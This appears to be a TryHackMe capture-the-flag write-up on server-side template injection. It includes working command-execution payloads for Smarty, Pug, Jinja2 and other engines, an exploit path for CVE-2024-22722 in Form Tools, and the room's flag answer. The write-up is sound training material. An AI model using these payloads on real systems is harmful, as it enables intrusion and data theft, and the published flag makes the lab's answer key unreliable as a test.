# TryHackMe WEB1 — Injection Module
## Room 3: Server-side Template Injection (SSTI)

| | |
|---|---|
| **Platform** | TryHackMe |
| **Path** | Web Application Pentester Level 1 (WEB1) |
| **Module** | Injection Attacks |
| **Difficulty** | Medium |
| **Engines covered** | Smarty (PHP), Pug (Node.js), Jinja2 (Python) |
| **Goal** | Detect and exploit SSTI across three engines, automate with SSTImap, then exploit a real app (FormTools) in the Extra Mile |

---

## Task 1–3 — Concepts & Detection

**SSTI:** user input is concatenated into a template (rather than passed as data), so the engine evaluates attacker-controlled template syntax server-side → often RCE.

### Detection payloads per engine

| Engine | Detection payload | Output if vulnerable |
|---|---|---|
| Jinja2 / Twig | `{{7*7}}` | `49` |
| Pug / Jade | `#{7*7}` | `49` |
| FreeMarker / Tornado | `${7*7}` | `49` |
| ERB | `<%= 7*7 %>` | `49` |
| Smarty | `{'Hello'\|upper}` | `HELLO` |

**Engine distinction trick:** `{{7*'7'}}` → Twig gives `49`, Jinja2 gives `7777777`.

---

## Task 4 — PHP: Smarty

### Confirm SSTI

```smarty
{'Hello'|upper}
```

Output: `HELLO` → Smarty is evaluating input.

### Command execution

```smarty
{system("ls")}
```

Lists files in the server directory — including a hidden flag file.

### Read the flag

```smarty
{system("cat <hidden-filename>")}
```

**Answer:** the flag = contents of the hidden text file in the server directory.

> Why it works: Smarty allows PHP function calls inside `{...}` tags when PHP-function access is enabled. `system()` is a PHP function that executes OS commands.

---

## Task 5 — Node.js: Pug

### Confirm SSTI

```pug
#{7*7}
```

Output: `49` → Pug is evaluating the interpolation.

### Command execution

```pug
#{root.process.mainModule.require('child_process').spawnSync('ls', ['-lah']).stdout}
```

### Gotcha: argument splitting

```js
spawnSync('ls -lah')       // ❌ looks for a program literally named "ls -lah"
spawnSync('ls', ['-lah'])  // ✅ command + args list
```

### Read the flag

```pug
#{root.process.mainModule.require('child_process').spawnSync('cat', ['<hidden-filename>']).stdout}
```

**Answer:** the flag = contents of the hidden file.

---

## Task 6 — Python: Jinja2

### Confirm SSTI

```jinja
{{7*7}}
```

Output: `49`.

### Enumerate available classes

```jinja
{{"".__class__.__mro__[1].__subclasses__()}}
```

Returns all loaded Python classes. Note the index of a useful class (e.g. `subprocess.Popen`) — **the index varies per environment** (e.g. `[157]` in this lab).

### Command execution

```jinja
{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output(["ls", "-lah"])}}
```

### Gotcha: argument splitting (same as Pug)

```python
check_output("ls -lah")      # ❌
check_output(["ls", "-lah"])  # ✅
```

### Read the flag

```jinja
{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output(["cat", "<hidden-filename>"])}}
```

**Answer:** the flag = contents of the hidden file.

---

## Task 7 — Automating Exploitation (SSTImap)

[SSTImap](https://github.com/vladko312/SSTImap) automates engine detection and exploitation.

```bash
python3 sstimap.py -X POST -u 'http://ssti.thm:8002/mako/' -d 'page='
```

Capabilities: template engine detection, command execution, file read/write, reverse shells, code evaluation.

---

## Task 8 — Extra-Mile Challenge (FormTools, CVE-2024-22722)

Target: `http://ssti.thm:8080/` — **Form Tools 3.1.1** (PHP), credentials `admin:admin`.

### Identify the vulnerability

- Fingerprint → Form Tools 3.1.1
- Research → **CVE-2024-22722**: SSTI via the **Group Name** field, evaluated by Smarty `{eval var=$group_info.group_name}`

### Exploit path

1. Log in as `admin:admin`.
2. **Forms → select form → Views → Add New Group**.
3. Enter the detection payload in the Group Name and save:

```
{{7*'7'}}
```

The Views page renders `49` instead of the literal string → SSTI confirmed.

4. Command execution:

```smarty
{system("ls")}
```

5. Enumerate the web root, find the random `.txt` flag file:

```smarty
{system("ls /var/www/html")}
```

6. Read it:

```smarty
{system("cat /var/www/html/<random-name>.txt")}
```

**Answer:** flag → **`THM{w0rK1Ng_sST1}`**

---

## Task 9–10 — Mitigation & Conclusion

**Defensive measures:**

- **Never concatenate user input into templates** — pass input as data via the template context.
- Use **logic-less / sandboxed** template engines where possible.
- **Disable dangerous features**: PHP function calls in Smarty, `child_process` access in Node, dangerous built-ins in Jinja2.
- Validate/escape input; prefer allow-lists over blacklists.
- Keep template engines patched (e.g. Handlebars GHSA-q42p-pg8m-cqh6).

---

## Engine Cheat Sheet

| Engine | Language | Detection | RCE payload |
|---|---|---|---|
| Smarty | PHP | `{'Hello'\|upper}` | `{system("id")}` |
| Pug | Node.js | `#{7*7}` | `#{root.process.mainModule.require('child_process').spawnSync('id').stdout}` |
| Jinja2 | Python | `{{7*7}}` | `{{cycler.__init__.__globals__.os.popen('id').read()}}` (or subclasses chain) |
| Twig | PHP | `{{7*7}}` | `{{['id']\|filter('system')}}` |
| Tornado | Python | `${7*7}` | `{% import os %}{{os.system('id')}}` |
| FreeMarker | Java | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB | Ruby | `<%= 7*7 %>` | `<%= system("id") %>` |
| Handlebars | Node.js | `{{this}}` | documented `Function` constructor chain |

---

## Key Takeaways

1. **Detect first, fingerprint second** — a math payload that evaluates proves SSTI; syntax differences identify the engine.
2. **Each engine has its own gadget** — PHP functions (Smarty), `child_process` (Pug), Python object internals (Jinja2).
3. **Command + args must be separate** — `spawnSync('ls', ['-lah'])`, `check_output(['ls','-lah'])`.
4. **Indexes vary** — enumerate `__subclasses__()` to find the right class index per target.
5. **Automation** — SSTImap speeds up detection, but manual payloads are needed when filters/sandboxes interfere.
6. **Real-world case** — CVE-2024-22722 (FormTools) shows the same bug class in production software.
